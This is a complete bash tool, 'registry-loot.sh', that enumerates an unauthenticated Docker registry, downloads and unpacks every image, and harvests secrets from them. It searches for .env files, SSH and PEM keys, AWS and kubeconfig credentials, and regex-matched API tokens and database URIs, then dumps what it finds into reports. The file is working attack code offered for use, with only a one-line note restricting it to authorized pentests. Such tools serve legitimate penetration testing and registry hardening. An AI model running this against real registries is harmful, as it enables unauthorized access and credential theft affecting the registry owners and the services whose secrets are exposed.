#!/usr/bin/env bash
#
# registry-loot.sh — enumerate + loot an unauthenticated Docker registry
#
# Pure bash/curl/tar/python3 — no external tools needed.
# For authorized pentest work only.
#
# Usage:
#   ./registry-loot.sh <target>:<port> [--https] [--out DIR] [--max-size-mb N]
#
# Example:
#   ./registry-loot.sh 10.0.0.5:5000
#   ./registry-loot.sh registry.internal:5000 --https --out /tmp/loot
#
set -u

###############################################################################
# Arg parsing
###############################################################################
SCHEME="http"
OUTDIR="./registry-loot-$(date +%Y%m%d-%H%M%S)"
MAX_SIZE_MB=500   # per-blob sanity cap

TARGET=""
while [[ $# -gt 0 ]]; do
  case "$1" in
    --https)        SCHEME="https"; shift ;;
    --out)          OUTDIR="$2"; shift 2 ;;
    --max-size-mb)  MAX_SIZE_MB="$2"; shift 2 ;;
    -h|--help)
      sed -n '2,15p' "$0"; exit 0 ;;
    *)
      if [[ -z "$TARGET" ]]; then TARGET="$1"; shift
      else echo "Unknown arg: $1" >&2; exit 1; fi ;;
  esac
done

if [[ -z "$TARGET" ]]; then
  echo "Usage: $0 <target>:<port> [--https] [--out DIR] [--max-size-mb N]" >&2
  exit 1
fi

BASE="${SCHEME}://${TARGET}"
CURL_OPTS=(-sk --max-time 60)

###############################################################################
# Colours / logging
###############################################################################
if [[ -t 1 ]]; then
  C_R=$'\033[31m'; C_G=$'\033[32m'; C_Y=$'\033[33m'
  C_B=$'\033[34m'; C_M=$'\033[35m'; C_C=$'\033[36m'; C_N=$'\033[0m'
else
  C_R=""; C_G=""; C_Y=""; C_B=""; C_M=""; C_C=""; C_N=""
fi

log()  { echo "${C_B}[*]${C_N} $*"; }
ok()   { echo "${C_G}[+]${C_N} $*"; }
warn() { echo "${C_Y}[!]${C_N} $*"; }
err()  { echo "${C_R}[x]${C_N} $*" >&2; }
hit()  { echo "${C_M}[HIT]${C_N} $*"; }

###############################################################################
# Dependency check
###############################################################################
for bin in curl tar gzip python3 grep find file; do
  if ! command -v "$bin" >/dev/null 2>&1; then
    err "Missing required binary: $bin"; exit 1
  fi
done

###############################################################################
# Sanity check: is this actually a registry?
###############################################################################
log "Target:  $BASE"
log "Output:  $OUTDIR"

probe=$(curl "${CURL_OPTS[@]}" -o /dev/null -w "%{http_code}|%{header_json}" \
        -D /tmp/reg-headers.$$ "$BASE/v2/" 2>/dev/null || true)

HTTP_CODE=$(curl "${CURL_OPTS[@]}" -o /dev/null -w "%{http_code}" "$BASE/v2/" 2>/dev/null || echo 000)

if [[ "$HTTP_CODE" == "000" ]]; then
  err "Cannot reach $BASE/v2/ — check host/port/scheme"; exit 1
fi

api_version=$(curl "${CURL_OPTS[@]}" -I "$BASE/v2/" 2>/dev/null \
              | tr -d '\r' | awk -F': ' 'tolower($1)=="docker-distribution-api-version"{print $2}')

if [[ -n "$api_version" ]]; then
  ok "Confirmed Docker Registry — API version: $api_version"
else
  warn "No Docker-Distribution-API-Version header. Continuing anyway (HTTP $HTTP_CODE)"
fi

# Check auth posture
auth_header=$(curl "${CURL_OPTS[@]}" -I "$BASE/v2/" 2>/dev/null \
              | tr -d '\r' | awk -F': ' 'tolower($1)=="www-authenticate"{print $2}')

if [[ "$HTTP_CODE" == "200" && -z "$auth_header" ]]; then
  ok "No authentication required (HTTP 200 on /v2/)"
elif [[ -n "$auth_header" ]]; then
  warn "Auth challenge present: $auth_header"
  warn "Script will attempt unauthenticated enumeration anyway"
fi

mkdir -p "$OUTDIR"/{catalog,manifests,blobs,unpacked,findings}
cd "$OUTDIR" || { err "Cannot cd to $OUTDIR"; exit 1; }

###############################################################################
# 1. Enumerate catalog
###############################################################################
log "Fetching catalog…"
curl "${CURL_OPTS[@]}" "$BASE/v2/_catalog?n=10000" -o catalog/catalog.json

if ! python3 -c "import json,sys; json.load(open('catalog/catalog.json'))" 2>/dev/null; then
  err "Catalog response is not valid JSON. Dumping first 200 bytes:"
  head -c 200 catalog/catalog.json; echo
  exit 1
fi

python3 -c "
import json
d = json.load(open('catalog/catalog.json'))
for r in d.get('repositories', []):
    print(r)
" > catalog/images.txt

IMG_COUNT=$(wc -l < catalog/images.txt)
ok "Catalog: $IMG_COUNT repositories"
if [[ "$IMG_COUNT" -eq 0 ]]; then
  warn "Empty catalog. Registry may require auth for _catalog, or really is empty."
  exit 0
fi

###############################################################################
# 2. Enumerate tags
###############################################################################
log "Fetching tags for every repository…"
: > catalog/refs.txt

while IFS= read -r image; do
  [[ -z "$image" ]] && continue
  tags_json=$(curl "${CURL_OPTS[@]}" "$BASE/v2/${image}/tags/list" 2>/dev/null)
  python3 -c "
import json, sys
try:
    d = json.loads('''$tags_json''')
    for t in d.get('tags') or []:
        print('${image}:' + t)
except Exception:
    pass
" >> catalog/refs.txt
done < catalog/images.txt

REF_COUNT=$(wc -l < catalog/refs.txt)
ok "Total image:tag refs: $REF_COUNT"

if [[ "$REF_COUNT" -eq 0 ]]; then
  warn "No tags resolved. Nothing to pull."
  exit 0
fi

###############################################################################
# 3. Helper: fetch + unpack one ref
###############################################################################
# Globals used: BASE, CURL_OPTS, MAX_SIZE_MB
fetch_and_unpack() {
  local ref="$1"
  local image="${ref%:*}"
  local tag="${ref##*:}"
  local safe
  safe=$(echo "$ref" | tr '/:' '__')

  local manifest_file="manifests/${safe}.json"
  local unpack_dir="unpacked/${safe}"

  # Fetch manifest — ask for every format we can handle
  local http_code
  http_code=$(curl "${CURL_OPTS[@]}" -o "$manifest_file" -w "%{http_code}" \
    -H "Accept: application/vnd.oci.image.manifest.v1+json" \
    -H "Accept: application/vnd.oci.image.index.v1+json" \
    -H "Accept: application/vnd.docker.distribution.manifest.v2+json" \
    -H "Accept: application/vnd.docker.distribution.manifest.list.v2+json" \
    "$BASE/v2/${image}/manifests/${tag}")

  if [[ "$http_code" != "200" ]]; then
    warn "  manifest fetch failed ($http_code): $ref"
    return 1
  fi

  # Resolve multi-arch index → pick linux/amd64 (or first available)
  local media_type
  media_type=$(python3 -c "
import json
try:
    d = json.load(open('$manifest_file'))
    print(d.get('mediaType',''))
except Exception as e:
    pass
")

  if [[ "$media_type" == *"manifest.list"* ]] || [[ "$media_type" == *"image.index"* ]]; then
    # Pick a platform-specific digest
    local plat_digest
    plat_digest=$(python3 -c "
import json
d = json.load(open('$manifest_file'))
mans = d.get('manifests', [])
# prefer linux/amd64, else linux/arm64, else first
best = None
for m in mans:
    p = m.get('platform', {})
    if p.get('os')=='linux' and p.get('architecture')=='amd64':
        best = m; break
if not best:
    for m in mans:
        p = m.get('platform', {})
        if p.get('os')=='linux' and p.get('architecture')=='arm64':
            best = m; break
if not best and mans:
    best = mans[0]
if best:
    print(best.get('digest',''))
")

    if [[ -n "$plat_digest" ]]; then
      curl "${CURL_OPTS[@]}" -o "$manifest_file" \
        -H "Accept: application/vnd.oci.image.manifest.v1+json" \
        -H "Accept: application/vnd.docker.distribution.manifest.v2+json" \
        "$BASE/v2/${image}/manifests/${plat_digest}" || return 1
    fi
  fi

  # Extract config + layer digests
  local config_digest
  config_digest=$(python3 -c "
import json
try:
    d = json.load(open('$manifest_file'))
    print((d.get('config') or {}).get('digest',''))
except Exception:
    pass
")

  local layers
  layers=$(python3 -c "
import json
try:
    d = json.load(open('$manifest_file'))
    for l in d.get('layers', []):
        print(l['digest'] + '|' + l.get('mediaType',''))
except Exception:
    pass
")

  if [[ -z "$layers" ]]; then
    warn "  no layers parsed: $ref"
    return 1
  fi

  # Fetch + record image config (env vars, entrypoint, labels — often has secrets)
  if [[ -n "$config_digest" ]]; then
    curl "${CURL_OPTS[@]}" -o "blobs/${safe}.config.json" \
      "$BASE/v2/${image}/blobs/${config_digest}" 2>/dev/null || true
  fi

  mkdir -p "$unpack_dir"

  # Pull + extract each layer
  local idx=0
  while IFS='|' read -r digest mtype; do
    [[ -z "$digest" ]] && continue
    idx=$((idx+1))
    local blob="blobs/${safe}.layer${idx}.blob"

    # Size check via HEAD
    local size
    size=$(curl "${CURL_OPTS[@]}" -I "$BASE/v2/${image}/blobs/${digest}" 2>/dev/null \
           | tr -d '\r' | awk -F': ' 'tolower($1)=="content-length"{print $2}' | tail -1)

    if [[ -n "$size" ]] && [[ "$size" -gt $((MAX_SIZE_MB*1024*1024)) ]]; then
      warn "  skipping layer $idx (${size} bytes > ${MAX_SIZE_MB}MB): $ref"
      continue
    fi

    curl "${CURL_OPTS[@]}" -L -o "$blob" "$BASE/v2/${image}/blobs/${digest}" 2>/dev/null || {
      warn "  layer fetch failed: $ref layer $idx"
      continue
    }

    # Detect compression and extract
    local ftype
    ftype=$(file -b "$blob" 2>/dev/null)

    if echo "$ftype" | grep -qi "gzip"; then
      tar -xzf "$blob" -C "$unpack_dir" 2>/dev/null || true
    elif echo "$ftype" | grep -qi "zstd"; then
      if command -v zstd >/dev/null 2>&1; then
        zstd -dc "$blob" 2>/dev/null | tar -x -C "$unpack_dir" 2>/dev/null || true
      else
        warn "  zstd-compressed layer but zstd not installed: $ref layer $idx"
      fi
    elif echo "$ftype" | grep -qi "tar archive\|POSIX tar"; then
      tar -xf "$blob" -C "$unpack_dir" 2>/dev/null || true
    else
      # Last resort — try gzip then plain tar
      tar -xzf "$blob" -C "$unpack_dir" 2>/dev/null || \
        tar -xf "$blob" -C "$unpack_dir" 2>/dev/null || true
    fi

    # Free disk — delete blob after extraction
    rm -f "$blob"
  done <<< "$layers"

  return 0
}

###############################################################################
# 4. Secret hunting — runs against the merged filesystem
###############################################################################
hunt_secrets() {
  local unpack_dir="$1"
  local ref="$2"
  local report="findings/$(echo "$ref" | tr '/:' '__').txt"

  {
    echo "================================================================"
    echo "IMAGE: $ref"
    echo "Unpacked at: $unpack_dir"
    echo "================================================================"
    echo

    # --- Image config secrets (env vars, labels, entrypoint) ---
    local cfg="blobs/$(echo "$ref" | tr '/:' '__').config.json"
    if [[ -f "$cfg" ]]; then
      echo "### Image config Env / Cmd / Entrypoint / Labels ###"
      python3 -c "
import json
try:
    d = json.load(open('$cfg'))
    c = d.get('config', {}) or d.get('container_config', {})
    for k in ('Env','Cmd','Entrypoint','Labels','WorkingDir','User'):
        v = c.get(k)
        if v: print(f'{k}: {v}')
    for h in d.get('history', [])[:30]:
        cb = h.get('created_by','')
        if cb: print(f'HISTORY: {cb[:200]}')
except Exception as e:
    print('err:', e)
"
      echo
    fi

    # --- File-name-based hunts ---
    echo "### High-value file locations ###"
    find "$unpack_dir" \( \
         -name ".env" -o -name ".env.*" -o -name "*.env" \
      -o -name "id_rsa" -o -name "id_rsa.pub" -o -name "id_ed25519" -o -name "id_ed25519.pub" \
      -o -name "id_dsa" -o -name "id_ecdsa" \
      -o -name "authorized_keys" -o -name "known_hosts" \
      -o -name "*.pem" -o -name "*.key" -o -name "*.pfx" -o -name "*.p12" \
      -o -name "credentials" -o -name "credentials.json" \
      -o -name "config.json" -o -name ".npmrc" -o -name ".pypirc" \
      -o -name ".netrc" -o -name ".git-credentials" \
      -o -name "kubeconfig" -o -name ".kubeconfig" \
      -o -name "terraform.tfstate" -o -name "terraform.tfstate.backup" \
      -o -name "wp-config.php" -o -name "settings.py" -o -name "local_settings.py" \
      -o -name "application.properties" -o -name "application.yml" -o -name "application.yaml" \
      -o -name "appsettings.json" -o -name "appsettings.*.json" \
      -o -name "database.yml" -o -name "secrets.yml" -o -name "secrets.yaml" \
      \) 2>/dev/null

    echo
    echo "### Sensitive path locations ###"
    find "$unpack_dir" -type d \( \
         -path "*/.aws" -o -path "*/.kube" -o -path "*/.ssh" \
      -o -path "*/.docker" -o -path "*/.gnupg" -o -path "*/.azure" \
      -o -path "*/.gcp" -o -path "*/.config/gcloud" \
      -o -path "*/.git" \
    \) 2>/dev/null

    # Show contents of shallow config files (safely size-limited)
    echo
    echo "### Small config-like files (< 20KB) content preview ###"
    find "$unpack_dir" -type f \( \
         -name ".env*" -o -name "*.env" -o -name "credentials" \
      -o -name ".git-credentials" -o -name ".netrc" -o -name ".npmrc" \
      -o -name ".pypirc" -o -name "config" -path "*/.aws/*" \
      \) -size -20k 2>/dev/null | while read -r f; do
        echo "--- $f ---"
        # Avoid binary garbage
        if file "$f" 2>/dev/null | grep -qi "text\|ASCII\|UTF-8"; then
          head -c 10000 "$f"
          echo
        else
          echo "(binary or empty, skipped)"
        fi
      done

    echo
    echo "### Regex hits for secret-like strings ###"
    # Scan text files. Include common secret patterns.
    grep -rEHnI --binary-files=without-match \
      --include="*.env*" --include="*.yml" --include="*.yaml" \
      --include="*.json" --include="*.xml" --include="*.conf" --include="*.config" \
      --include="*.properties" --include="*.ini" --include="*.toml" \
      --include="*.py" --include="*.rb" --include="*.php" --include="*.js" \
      --include="*.ts" --include="*.go" --include="*.java" --include="*.cs" \
      --include="*.sh" --include="*.bash" --include="Dockerfile*" \
      -e '(password|passwd|pwd)[[:space:]]*[:=][[:space:]]*["'"'"']?[^"'"'"'[:space:]]{6,}' \
      -e '(secret|token|api[_-]?key|access[_-]?key|private[_-]?key|bearer)[[:space:]]*[:=][[:space:]]*["'"'"']?[A-Za-z0-9_\-\.\/+=]{12,}' \
      -e 'AKIA[0-9A-Z]{16}' \
      -e 'ASIA[0-9A-Z]{16}' \
      -e 'ghp_[A-Za-z0-9]{30,}' \
      -e 'gho_[A-Za-z0-9]{30,}' \
      -e 'ghu_[A-Za-z0-9]{30,}' \
      -e 'ghs_[A-Za-z0-9]{30,}' \
      -e 'ghr_[A-Za-z0-9]{30,}' \
      -e 'github_pat_[A-Za-z0-9_]{60,}' \
      -e 'xox[baprs]-[A-Za-z0-9\-]{10,}' \
      -e 'sk_live_[A-Za-z0-9]{20,}' \
      -e 'sk_test_[A-Za-z0-9]{20,}' \
      -e 'AIza[A-Za-z0-9_\-]{30,}' \
      -e 'eyJ[A-Za-z0-9_\-]{10,}\.eyJ[A-Za-z0-9_\-]{10,}\.' \
      -e '-----BEGIN[[:space:]]*(RSA|OPENSSH|DSA|EC|PGP|ENCRYPTED)' \
      -e 'mongodb(\+srv)?://[^[:space:]"'"'"']+' \
      -e 'postgres(ql)?://[^[:space:]"'"'"']+' \
      -e 'mysql://[^[:space:]"'"'"']+' \
      -e 'redis://[^[:space:]"'"'"']+' \
      "$unpack_dir" 2>/dev/null | head -200

    echo
    echo "### Generic high-entropy / PEM file bodies ###"
    find "$unpack_dir" -type f \( -name "*.pem" -o -name "*.key" -o -name "id_rsa" -o -name "id_ed25519" \) -size -50k 2>/dev/null | while read -r f; do
        if grep -q "BEGIN" "$f" 2>/dev/null; then
          echo "--- KEY FILE: $f ---"
          head -c 5000 "$f"
          echo
        fi
      done

  } > "$report" 2>&1

  # Live summary to stdout
  local hits
  hits=$(grep -cE "^###|^AKIA|^ghp_|BEGIN|password|secret|token|api" "$report" 2>/dev/null || echo 0)
  if [[ "$hits" -gt 3 ]]; then
    hit "$(printf '%-60s → %s' "$ref" "findings/$(echo "$ref" | tr '/:' '__').txt")"
  fi
}

###############################################################################
# 5. Main loop — pull + unpack + hunt, every image
###############################################################################
log "Processing $REF_COUNT images…"
i=0
while IFS= read -r ref; do
  [[ -z "$ref" ]] && continue
  i=$((i+1))
  printf "${C_C}[%d/%d]${C_N} %s\n" "$i" "$REF_COUNT" "$ref"

  fetch_and_unpack "$ref" || continue

  safe=$(echo "$ref" | tr '/:' '__')
  hunt_secrets "unpacked/$safe" "$ref"
done < catalog/refs.txt

###############################################################################
# 6. Summary
###############################################################################
echo
ok "Done. Artifacts:"
echo "  • Catalog:       $OUTDIR/catalog/"
echo "  • Manifests:     $OUTDIR/manifests/"
echo "  • Image configs: $OUTDIR/blobs/*.config.json"
echo "  • Unpacked fs:   $OUTDIR/unpacked/<image>/"
echo "  • Findings:      $OUTDIR/findings/<image>.txt"
echo
ok "Quick triage:"
echo "  grep -l 'AKIA\\|ghp_\\|BEGIN RSA\\|password' $OUTDIR/findings/*.txt"
echo "  find $OUTDIR/unpacked -name '.env*' -o -name 'id_rsa' -o -path '*/.kube/*'"
echo
ok "Top findings preview:"
grep -lE 'AKIA|ghp_|BEGIN (RSA|OPENSSH)|password.*=.*[^[:space:]]{6,}|kubeconfig|aws_secret_access_key' \
  "findings/"*.txt 2>/dev/null | head -20

exit 0
